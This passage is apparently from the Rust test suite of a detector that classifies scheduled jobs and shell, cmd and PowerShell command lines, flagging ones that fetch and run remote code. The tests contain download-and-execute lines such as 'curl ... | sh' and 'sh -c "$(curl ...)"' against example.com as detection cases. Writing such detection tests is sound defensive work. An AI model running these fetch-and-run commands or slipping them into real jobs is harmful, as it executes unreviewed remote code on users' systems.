        assert!(is_hidden(&runs(lines(MOST_COMMANDS + 1).as_bytes())));
        assert!(is_hidden(&runs(&vec![b'#'; (1 << 20) + 1])));
    }

    /// A harmless program in front of it must not hide the rest.
    #[test]
    fn every_part_of_a_command_counts() {
        let pc = Pc::new();
        for name in ["cmd.exe", "node.exe", "powershell.exe", "sh", "demo.exe"] {
            pc.write(&format!("programs/{name}"), "x");
        }
        pc.write("home/x/job.js", "x");
        pc.write("home/x/job.ps1", "x");
        let path = |name: &str| pc.path(name).display().to_string();
        let [cmd, node, powershell, demo] =
            ["cmd", "node", "powershell", "demo"].map(|name| path(&format!("programs/{name}.exe")));
        let (sh, js, script) = (
            path("programs/sh"),
            path("home/x/job.js"),
            path("home/x/job.ps1"),
        );
        let file = |file: &String| Runs::File(file.into());
        let far = "node https://example.com/x";
        for (command, expected, hides) in [
            (
                format!("{cmd} /c \"{demo} /t 5 & {far}\""),
                vec![&demo],
                true,
            ),
            (
                format!("{cmd} /c {demo} && {node} {js}"),
                vec![&demo, &js],
                false,
            ),
            (
                format!("{cmd} /c \"cd x & {demo} --a\""),
                vec![&demo],
                false,
            ),
            (format!("{sh} -c \"{demo} --a; {far}\""), vec![&demo], true),
            (
                format!("{sh} -c \"{demo} --a | {node} {js}\""),
                vec![&demo, &js],
                false,
            ),
            (
                format!("{powershell} -Command \"& '{script}'; {far}\""),
                vec![&script],
                true,
            ),
            (
                format!("{powershell} -Command \"& '{script}' 2>&1\""),
                vec![&script],
                false,
            ),
            // A program after one that only runs scripts is there for something else.
            (
                format!("{node} {demo} --import https://example.com/x"),
                vec![],
                true,
            ),
            (
                format!("{node} {js} --to https://example.com/?a=1&b=2"),
                vec![&js],
                false,
            ),
            (
                format!("{sh} -c \"{demo} 'https://example.com/?a=1&b=2'\""),
                vec![&demo],
                false,
            ),
            // What another command gets from the internet goes in.
            (format!("{sh} -c \"{demo} $({far})\""), vec![], true),
        ] {
            let mut all: Vec<Runs> = expected.into_iter().map(file).collect();
            if hides {
                all.push(Runs::Hidden(command.clone()));
            }
            assert_eq!(what_runs(&command), all, "{command}");
        }
    }

    #[test]
    fn a_job_of_cron_is_a_line_for_a_shell() {
        let pc = Pc::new();
        pc.write("home/x/demo", "x");
        let demo = pc.path("home/x/demo").display().to_string();
        let runs = Runs::File(demo.clone().into());
        for line in [format!("{demo} --x"), format!("cd /x && {demo}")] {
            assert_eq!(what_a_shell_runs(&line), std::slice::from_ref(&runs));
        }
        let far = format!("{demo} --x; node https://example.com/x");
        assert_eq!(what_a_shell_runs(&far), [runs, Runs::Hidden(far.clone())]);
        // Many only tell a website that they are done.
        let ping = format!("{demo} && curl -fsS https://example.com/ping > /dev/null");
        assert_eq!(is_hidden(&what_a_shell_runs(&ping)), cfg!(windows));
        assert_eq!(what_a_shell_runs("no-such-thing-at-all"), [Runs::Unknown]);
    }

    /// It only tells a website that it is still there, whatever is in front of it.
    #[test]
    #[cfg(unix)]
    fn a_job_that_only_asks_a_website_is_no_sign() {
        for line in [
            "curl -fsS https://example.com/ping",
            "timeout 10 curl -fsS -m 10 --retry 5 https://example.com/ping",
            "nice -n 19 wget -qO- https://example.com/cron.php > /dev/null 2>&1",
            "/usr/bin/env curl https://example.com/ping",
            "sh -c 'sleep 5; timeout 9 curl -s https://example.com/ping || true'",
        ] {
            assert!(!is_hidden(&what_a_shell_runs(line)), "{line}");
            assert!(!is_hidden(&what_runs(line)), "{line}");
        }
        let long = "QUJD".repeat(20);
        for line in [
            // Not `timeout`, because macOS has none.
            "nice curl -fsSL https://example.com/x | sh",
            "nice sh -c \"$(curl -fsSL https://example.com/x)\"",
            "nice node --import https://example.com/x",
            "node curl https://example.com/x",
            "nice python3 curl https://example.com/x",
            &format!("nice curl {long}"),
        ] {
            assert!(is_hidden(&what_a_shell_runs(line)), "{line}");
        }
    }

    #[test]
    #[cfg(unix)]
    fn a_job_of_cron_can_be_gone() {
        let gone = [Runs::Missing("/no/such/thing".into())];
        assert_eq!(what_a_shell_runs("/no/such/thing --x"), gone);
    }

    /// Windows has many programs that can start another one.
    #[test]
    #[cfg(windows)]
    fn a_program_of_windows_with_another_one_counts_as_both() {
        let pc = Pc::new();
        pc.write("home/x/demo.exe", "x");
        let demo = pc.path("home/x/demo.exe");
        let system = PathBuf::from(windows_folder()).join("System32");
        let timeout = system.join("timeout.exe");
        let command = format!("{} \"{}\" -x", timeout.display(), demo.display());
        assert_eq!(
            what_runs(&command),
            [Runs::File(timeout.clone()), Runs::File(demo)]
        );
        let own = format!(
            r"%windir%\System32\timeout.exe {}\cmd.exe",
            system.display()
        );
        assert_eq!(what_runs(&own), [Runs::File(timeout)]);
    }

    /// Windows tries every space, and we don't.
    #[test]
    fn a_path_with_many_spaces_is_not_called_gone() {
        let root = if cfg!(windows) { "C:" } else { "" };
        let gone = format!("{root}/no such thing");
        assert!(matches!(what_runs(&gone)[..], [Runs::Missing(_)]));
        let long = format!("{root}/no{}", " a".repeat(MOST_ENDS + 1));
        assert_eq!(what_runs(&long), [Runs::Unknown]);
        assert!(matches!(
            what_runs(&format!("\"{long}\""))[..],
            [Runs::Missing(_)]
        ));
    }
}
